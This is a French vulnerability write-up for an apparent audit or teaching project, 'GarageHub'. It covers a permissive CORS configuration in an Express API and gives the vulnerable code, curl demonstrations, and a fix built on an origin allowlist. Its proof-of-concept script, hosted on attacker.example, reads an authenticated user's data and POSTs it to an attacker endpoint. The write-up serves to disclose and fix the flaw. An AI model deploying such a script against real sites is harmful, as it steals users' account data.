# VULN-10 — CORS dangereux (`origin: true` + `credentials: true`)

**Zone :** middleware CORS Express
**Fichier vulnérable :** `backend/src/app.ts`

## Cause

```ts
// vulnerable
app.use(cors({ origin: true, credentials: true }));
```

`origin: true` répond `Access-Control-Allow-Origin: <origin demandé>` quelle qu'elle soit. Couplé à `credentials: true`, cela autorise n'importe quel site à appeler l'API avec les cookies/credentials de la victime.

## Démonstration

### Requête depuis une origine arbitraire

```bash
curl -i http://localhost:4000/api/health \
  -H 'Origin: https://attacker.example'
```

### Réponse vulnérable

```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://attacker.example
Access-Control-Allow-Credentials: true
Content-Type: application/json

{ "ok": true, "service": "garagehub-api" }
```

→ Le navigateur accepterait une requête depuis `attacker.example`. Si le frontend utilisait un cookie de session (cas typique en prod), un site malveillant pourrait appeler l'API au nom de la victime.

### PoC HTML attaque

```html
<!-- hébergé sur https://attacker.example -->
<script>
fetch('http://localhost:4000/api/auth/me', {
  credentials: 'include'
})
  .then(r => r.json())
  .then(data => fetch('https://attacker.example/leak', {
    method: 'POST',
    body: JSON.stringify(data)
  }));
</script>
```

Si une victime authentifiée sur GarageHub visite `attacker.example`, ses données sont exfiltrées.

> Note : GarageHub utilise actuellement un header `Authorization` côté front (pas un cookie). L'attaque CSRF directe via cookie ne fonctionne donc pas tel quel. La faille reste néanmoins une **mauvaise pratique critique** car (a) elle élimine une défense en profondeur utile et (b) elle deviendrait immédiatement exploitable si l'app migrait vers un cookie HttpOnly (cf. VULN-11 - correction future).

## Réponse sécurisée (branche `secure`)

```ts
// secure
const allowedOrigins = (process.env.CORS_ORIGINS ?? "http://localhost:3000")
  .split(",")
  .map((s) => s.trim());

app.use(cors({ origin: allowedOrigins, credentials: true }));
```

### Validation

```bash
curl -i http://localhost:4000/api/health \
  -H 'Origin: https://attacker.example'
```

```http
HTTP/1.1 200 OK
Content-Type: application/json
# Pas de header Access-Control-Allow-Origin → le navigateur rejette la réponse côté JS.

{ "ok": true, "service": "garagehub-api" }
```

```bash
curl -i http://localhost:4000/api/health \
  -H 'Origin: http://localhost:3000'
```

```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: http://localhost:3000
Access-Control-Allow-Credentials: true
```

## Capture (optionnel)

> `screenshots/vuln-10-cors-attacker-allowed.png`, `screenshots/vuln-10-cors-rejected.png`.
